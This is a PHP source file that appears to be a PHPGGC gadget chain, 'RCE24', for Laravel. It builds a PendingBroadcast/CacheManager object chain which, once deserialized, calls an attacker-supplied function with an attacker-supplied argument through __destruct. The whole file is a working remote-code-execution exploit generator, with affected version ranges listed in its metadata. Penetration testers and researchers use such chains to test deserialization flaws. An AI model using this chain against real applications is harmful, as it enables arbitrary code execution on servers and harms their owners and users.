<?php

namespace GadgetChain\Laravel;

class RCE24 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '12.43.0 <= 13.49.0+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The function receives a second argument, an array, after the parameter.
    This chain triggers an Error after code execution.';

    public function generate(array $parameters)
    {
        $function = $parameters['function'];
        $parameter = $parameters['parameter'];

        return new \Illuminate\Broadcasting\PendingBroadcast(
            new \Illuminate\Cache\CacheManager($function, $parameter)
        );
    }
}
